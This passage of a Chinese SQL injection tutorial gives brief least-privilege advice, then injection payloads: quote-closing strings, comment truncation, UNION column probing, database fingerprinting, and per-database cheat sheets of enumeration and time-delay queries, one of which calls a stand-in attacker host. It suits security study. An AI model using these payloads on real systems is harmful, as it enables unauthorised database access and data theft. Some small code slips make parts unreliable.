###  4、加密存储

对重要数据，不在表单中明文存储，而选择加密存储。

### 5、限制数据库权限和特权

将数据库用户的功能设置为最低要求；这将限制攻击者在设法获取访问权限时可以执行的操作。

mysql数据管理员权限查看，会展示出所有库，效果图如下


```
CREATE USER 'hack'@'localhost' IDENTIFIED BY '123456'; 

GRANT SELECT, INSERT ON mydb.* TO 'newuser'@'localhost';

##创建一个只针对mydb,有查询和新增的权限的账户

```

效果图如下


## （五）sql注入其他细节

当我们远程测试网站是否存在SQL注入，常常需要通过推理来进行大量测试。即看到网页上的执行结果，推理后台数据库是如何操作的。

### 1、可能存在SQL注入的功能点

SQL注入可以出现在任何从系统或接受用户输入的前段应用程序中。

换句话说，每个前端与后端数据库有交互的地方，都有可能存在SQL注入漏洞。

比如最常见的是在搜索和登录功能。但其他与数据库交互的地方也值得注意：如cookie中，XFF中。

### 2、闭合

在存在注入点的网页上，其后端代码可能是如下的几种格式：

```php
$sql = "SELECT * FROM users WHERE id = $id LIMIT 0,1";
$sql = "SELECT * FROM users WHERE id = '$id' LIMIT 0,1";
$sql = "SELECT * FROM users WHERE id = ('$id') LIMIT 0,1";
```

此时我们构造sql语句注入时，则要考虑闭合前面的引号括号。

因为如果注入后，破坏了原有的闭合，那么注入也会失败，所以闭合很重要，决定了最后是否可以注入成功。

如：

````php
$sql = "SELECT * FROM users WHERE id = '$id' LIMIT 0,1";
````

注入  `1' or 1=1 --+`

```php
$sql = "SELECT * FROM users WHERE id = '1' or 1=1 --+' LIMIT 0,1";
```

常见的闭合形式：

```
原代码：
'$id'
"$id"
('$id')
("$id")
(('id'))

闭合代码：
1' #
1" #
1') #
") #
')) #
```


常见的注释截断方法：

```
#
/*
-- -
;%00
`
```

最后，可以用and1=1，or 1=1 等语句确认闭合完成，漏洞存在。

### 3、测试列数

除了前文中提到的 order by 语句以外。

也可以用如下的形式来探测：

```
http://www.foo.com/index.asp?id=12+union+select+null,null-- 
```

不断增加 `null` 至不返回。

### 4、探测数据库指纹

在此前的实验中，我们都是使用MariaDB作为后端数据库的，其属于mysql系列数据库。

如果后端数据库不同，那么SQL注入的语句也会不同。有几种探测数据库指纹信息：

1. 第一种方法找出使用后端数据库是通过观察返回的错误应用程序。 以下是一些例子的错误消息:

MySql:

```sql
You have an error in your SQL syntax; check the manualthat corresponds to your MySQL server version for theright syntax to use near ''' at line 1
```

Oracle:

```
ORA-00933: SQL command not properly ended
```

MS SQL Server:

```
Microsoft SQL Native Client error ‘80040e14’Unclosed quotation mark after the character string
```

PostgreSQL:

```
Query failed: ERROR: syntax error at or near
```

2. 常见网页与数据库的关系。

**代码与数据库并不存在绑定关系，以下只能做参考。**

asp : Access/SQLServer

php : Mysql

jsp : Oracle

3. 利用语句探测数据库

一种最可靠的方法是根据数据库连接字符串方式的不同进行识别。

如我们查询字符串`farmsec`得到了一个结果，可以在请求中提交特殊的值，测试用各种方法连接，以生成`farmsec`字符串。如过查询结果相同，就可以确定是哪一种数据库。

```
Oracle:    'farm'||'sec'
MS-SQL:    'farm'+'sec'
MySQL:     'farm' 'sec'
PostgreSQL：'farm' || 'sec'
```

如果注入数字数据，可以使用下面的攻击语句来识别字符串。

每个语句在其对应的数据库中求值结果为0，在其他数据库中则会报错。

```
Oracle:    BITAND(1,1)-BITAND(1,1)
MS-SQL:    @@PACK_RECEIVED-@@PACK_RECEIVED
MySQL:     CONNECTION_ID()-CONNECTION_ID()
```

### 5、 各类数据库注入语句

不同的数据库，需要用不同的sql语句注入。

#### 5.1 MySQL数据库

| 释义          | SQL语句                                                      | 其他                  |
| ------------- | ------------------------------------------------------------ | --------------------- |
| 当前数据库    | SELECT database()                                            | -                     |
| 所有数据库    | SELECT schema\_name FROM information\_schema.schemata        | #版本>5.0             |
| -             | SELECT distinct(db) FROM mysql.db                            | #管理员权限才可以执行 |
| 查询表名      | SELECT table\_schema,table\_name FROM information\_schema.tables WHERE table\_schema != ‘mysql’ AND table\_schema != ‘information\_schema’ | -                     |
| 查询列名      | SELECT table\_schema, table\_name, column\_name FROM information\_schema.columns WHERE table\_schema != ‘mysql’ AND table\_schema != ‘information_schema’ | -                     |
| 获取版本      | SELECT @@version                                             | -                     |
| 当前用户      | SELECT user()                                                | -                     |
| -             | SELECT system_user()                                         | -                     |
| 用户权限      | SELECT grantee, privilege\_type, is\_grantable FROM information\_schema.user\_privileges | #用户权限             |
| -             | SELECT grantee, table\_schema, privilege\_type FROM information\_schema.schema\_privileges | #数据库权限           |
| -             | SELECT table\_schema, table\_name, column\_name, privilege\_type FROM information\_schema.column\_privileges | #字段的权限           |
| 列出DBA账户   | SELECT host, user FROM mysql.user WHERE Super_priv = ‘Y’     | -                     |
| 选择第N行     | SELECT host,user FROM user ORDER BY host LIMIT 1 OFFSET 0    | #行从0开始编号        |
| -             | SELECT host,user FROM user ORDER BY host LIMIT 1 OFFSET 1    | #行从0开始编号        |
| 选择第N个字符 | SELECT substr(‘abcd’, 3, 1)                                  | #返回c                |
| ASCII值-字符  | SELECT char(65)                                              | #返回A                |
| 字符-ASCII值  | SELECT ascii(‘A’)                                            | #返回65               |
| 字符串连接    | SELECT CONCAT(‘A’,‘B’)                                       | #返回AB               |
| -             | SELECT CONCAT(‘A’,‘B’,‘C’)                                   | #返回ABC              |
| 时间睡眠      | SELECT BENCHMARK(1000000,MD5(‘A’))                           | -                     |
| -             | SELECT SLEEP(5)                                              | #版本>= 5.0.12        |

#### 5.2 Oracle数据库

| 释义          | SQL语句                                                      | 其他              |
| ------------- | ------------------------------------------------------------ | ----------------- |
| 当前数据库    | SELECT global\_name FROM global\_name                        | —                 |
| -             | SELECT name FROM v$database                                  | —                 |
| -             | SELECT instance_name FROM v$instance                         | —                 |
| -             | SELECT SYS.DATABASE_NAME FROM DUAL                           | —                 |
| 所有数据库    | SELECT DISTINCT owner FROM all_tables                        | —                 |
| 查询表名      | SELECT table\_name FROM all\_tables                          | —                 |
| -             | SELECT owner, table\_name FROM all\_tables                   | —                 |
| 查询列名      | SELECT column\_name FROM all\_tab\_columns WHERE table\_name = ‘blah’ | —                 |
| -             | SELECT column\_name FROM all\_tab\_columns WHERE table\_name = ‘blah’ and owner = ‘foo’ | —                 |
| 获取版本      | SELECT banner FROM v$version WHERE banner LIKE ‘Oracle%’     | —                 |
| -             | SELECT banner FROM v$version WHERE banner LIKE ‘TNS%’        | —                 |
| -             | SELECT version FROM v$instance                               | —                 |
| 当前用户      | SELECT user FROM dual                                        | —                 |
| 用户权限      | SELECT * FROM session_privs                                  | #当前权限         |
| -             | SELECT * FROM dba\_sys\_privs WHERE grantee = ‘DBSNMP’       | #列出用户的权限   |
| 列出DBA账户   | SELECT DISTINCT grantee FROM dba\_sys\_privs WHERE ADMIN_OPTION = ‘YES’ | —                 |
| 选择第N行     | SELECT username FROM (SELECT ROWNUM r, username FROM all_users ORDER BY username) WHERE r=9 | #第九行           |
| 选择第N个字符 | SELECT substr(‘abcd’, 3, 1) FROM dual                        | #第3个字符c       |
| ASCII值-字符  | SELECT chr(65) FROM dual                                     | #返回A            |
| 字符-ASCII值  | SELECT ascii(‘A’) FROM dual                                  | #返回65           |
| 字符串连接    | SELECT ‘A’ \| ‘B’ FROM dual                                  | #返回AB           |
| 时间睡眠      | SELECT UTL\_INADDR.get\_host_name(‘10.0.0.1’) FROM dual      | #如果反向查询很慢 |
| -             | SELECT UTL\_INADDR.get\_host_address(‘blah.attacker.com’) FROM dual | #如果正向查询很慢 |

#### 5.3 MSSQL数据库

| 释义          | SQL语句                                                      | 其他                             |
| ------------- | ------------------------------------------------------------ | -------------------------------- |
| 当前数据库    | SELECT DB_NAME()                                             | -                                |
| 所有数据库    | SELECT name FROM master…sysdatabases                         | -                                |
| -             | SELECT DB_NAME(N)                                            | #N为0,1,2,…                      |
| 查询表名      | SELECT name FROM master…sysobjects WHERE xtype = ‘U’         | -                                |
| -             | SELECT name FROM someotherdb…sysobjects WHERE xtype = ‘U’    | -                                |
| 查询列名      | SELECT name FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = ‘mytable’) | #当前数据库                      |
| -             | SELECT master…syscolumns.name, TYPE_NAME(master…syscolumns.xtype) FROM master…syscolumns, master…sysobjects WHERE master…syscolumns.id=master…sysobjects.id AND master…sysobjects.name=‘sometable’ | #列出master…sometable的列名称    |
| 获取版本      | SELECT @@version                                             | -                                |
| 当前用户      | SELECT user_name()                                           | -                                |
| -             | SELECT system_user                                           | -                                |
| -             | SELECT user                                                  | -                                |
| 用户权限      | SELECT permission\_name FROM master…fn\_my_permissions(null,‘DATABASE’) | #当前数据库权限                  |
| -             | SELECT is_srvrolemember(‘sysadmin’)                          | #当前用户权限                    |
| 列出DBA账户   | SELECT is_srvrolemember(‘sysadmin’)                          | #当前用户是否是管理员，是则返回1 |
| 选择第N行     | SELECT TOP 1 name FROM (SELECT TOP 9 name FROM master…syslogins ORDER BY name ASC) sq ORDER BY name DESC | #返回第九行                      |
| 选择第N个字符 | SELECT substring(‘abcd’, 3, 1)                               | #返回c                           |
| ASCII值-字符  | SELECT char(0×41)                                            | #返回A                           |
| 字符-ASCII值  | SELECT ascii(‘A’)                                            | #返回65                          |
| 字符串连接    | SELECT ‘A’ + ‘B’                                             | #返回AB                          |
| 时间睡眠      | WAITFOR DELAY ‘0:0:5’                                        | #睡眠5秒                         |

#### 5.4 PostgreSQL数据库

| 释义          | SQL语句                                                      | 其他            |
| ------------- | ------------------------------------------------------------ | --------------- |
| 当前数据库    | SELECT current_database()                                    | -               |
| 所有数据库    | SELECT datname FROM pg_database                              | -               |
| 查询表名      | SELECT relname, A.attname FROM pg\_class C, pg\_namespace N,pg\_attribute A, pg\_type T WHERE (C.relkind=‘r’) AND (N.oid=C.relnamespace) AND (A.attrelid=C.oid) AND (A.atttypid=T.oid) AND (A.attnum>0) AND (NOT A.attisdropped) AND (N.nspname ILIKE ‘public’) | -               |
| 查询列名      | SELECT c.relname FROM pg\_catalog.pg\_class c LEFT JOIN pg\_catalog.pg\_namespace n ON n.oid = c.relnamespace WHERE c.relkind IN (‘r’,") AND n.nspname NOT IN (‘pg\_catalog’, ‘pg\_toast’) AND pg\_catalog.pg\_table\_is\_visible(c.oid) | -               |
| 获取版本      | SELECT version()                                             | -               |
| 当前用户      | SELECT user;                                                 | -               |
| -             | SELECT current_user;                                         | -               |
| -             | SELECT session_user;                                         | -               |
| -             | SELECT usename FROM pg_user;                                 | -               |
| -             | SELECT getpgusername();                                      | -               |
| 用户权限      | SELECT usename, usecreatedb, usesuper, usecatupd FROM pg_user | -               |
| 列出DBA账户   | SELECT usename FROM pg_user WHERE usesuper IS TRUE           | -               |
| 选择第N行     | SELECT usename FROM pg_user ORDER BY usename LIMIT 1 OFFSET 0 | #从0行开始编号  |
| -             | SELECT usename FROM pg_user ORDER BY usename LIMIT 1 OFFSET 1; | -               |
| 选择第N个字符 | SELECT substr(‘abcd’, 3, 1)                                  | #返回c          |
| ASCII值-字符  | SELECT chr(65)                                               | #返回A          |
| 字符-ASCII值  | SELECT ascii(‘A’)                                            | #返回65         |
| 字符串连接    | SELECT ‘A’ \| ‘B’                                            | #返回AB         |
| 时间睡眠      | SELECT pg_sleep(10)                                          | #睡眠10秒       |
| -             | SELECT sleep(10)                                             | #创建自定义睡眠 |


##


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
